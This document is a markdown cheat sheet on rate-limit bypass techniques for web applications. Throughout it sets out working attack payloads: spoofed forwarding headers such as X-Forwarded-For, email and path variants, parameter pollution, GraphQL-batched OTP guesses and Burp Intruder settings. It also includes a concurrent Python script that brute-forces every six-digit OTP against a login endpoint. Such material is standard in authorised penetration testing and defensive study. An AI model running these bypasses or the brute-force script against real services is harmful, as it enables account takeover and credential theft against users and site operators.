# ⏱️ Rate Limit Bypass

## Overview

Rate limiting controls how many requests a client can make in a given timeframe. Bypassing it allows brute-forcing credentials, OTPs, discount codes, or any other per-request-limited function.

---

## IP-Based Bypasses (Header Spoofing)

Many systems rate-limit by source IP but trust forwarding headers:

```
X-Forwarded-For: 1.1.1.1          ← change per request
X-Real-IP: 1.1.1.2
X-Originating-IP: 1.1.1.3
X-Client-IP: 1.1.1.4
X-Remote-IP: 1.1.1.5
X-Remote-Addr: 1.1.1.6
True-Client-IP: 1.1.1.7
CF-Connecting-IP: 1.1.1.8         ← Cloudflare
```

---

## Account-Based Bypass

```
# Rate limit tied to user account (email/username field)
# Try:
test@target.com         → rate limited after 3 attempts
TEST@target.com         → fresh limit (different string)
test+1@target.com       → may be treated as different account
test@target.com.        → trailing dot bypass
```

---

## Path/Endpoint Variation

```
/api/login         → rate limited
/api/login/        → separate counter?
/api/Login         → case-insensitive?
/API/login         → different path?
/api/v1/login      → different version?
```

---

## Parameter Pollution

```
POST /api/otp
{"otp": "123456", "otp": "654321"}
# Some parsers take the last value, rate limiter checks the first

# URL parameter pollution
POST /api/otp?otp=123456&otp=654321
```

---

## Race Condition to Bypass

```python
import concurrent.futures, requests

def submit(otp):
    return requests.post("https://target.com/verify",
                         json={"otp": otp},
                         cookies={"session": "TOKEN"})

# Send 1000 OTPs simultaneously
with concurrent.futures.ThreadPoolExecutor(max_workers=50) as ex:
    futures = [ex.submit(submit, str(i).zfill(6)) for i in range(1000000)]
    for f in concurrent.futures.as_completed(futures):
        r = f.result()
        if "success" in r.text:
            print("Found:", r.request.body)
            break
```

---

## Session/Cookie Rotation

```bash
# If rate limit is tied to session cookie, create fresh sessions
# Register multiple accounts programmatically
# Use each session for one attempt then rotate
```

---

## Delay-Based Bypass

```
# Some rate limits reset after N seconds
# Wait exactly reset period between attempts
# Or use slow request rate (1 req/s if limit is 10req/min)
```

---

## GraphQL Batching (OTP Bypass)

```json
[
  {"query": "mutation { verify(otp: \"0001\") { success } }"},
  {"query": "mutation { verify(otp: \"0002\") { success } }"},
  {"query": "mutation { verify(otp: \"0003\") { success } }"}
]
```

100 OTPs in a single HTTP request, bypassing per-request rate limits.

---

## Burp Intruder Tips

```
# Pitchfork attack with IP rotation:
# Payload 1: OTP codes (000000–999999)
# Payload 2: Random IPs for X-Forwarded-For

# Configure:
Attack type: Pitchfork
Payload set 1: Numbers (000000–999999, step 1)
Payload set 2: Custom list of IPs

# Add X-Forwarded-For header in Intruder position:
X-Forwarded-For: §1.2.3.4§
```

---

## Checklist

- [ ] Identify rate-limited endpoints (login, OTP, password reset)
- [ ] Add X-Forwarded-For with rotating IPs
- [ ] Try case variation in email/username field
- [ ] Try `+tag` variants in email (Gmail trick)
- [ ] Test path variation (trailing slash, case, version)
- [ ] Test parameter pollution
- [ ] Test race condition with concurrent requests
- [ ] Try GraphQL batching on applicable APIs
- [ ] Test with Burp Intruder + IP rotation

---

## References

- [HackTricks - Rate Limit Bypass](https://book.hacktricks.xyz/pentesting-web/login-bypass/rate-limit-bypass)
- [PayloadsAllTheThings - Rate Limit Bypass](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/HTTP%20Bypass/rate-limit-bypass.md)
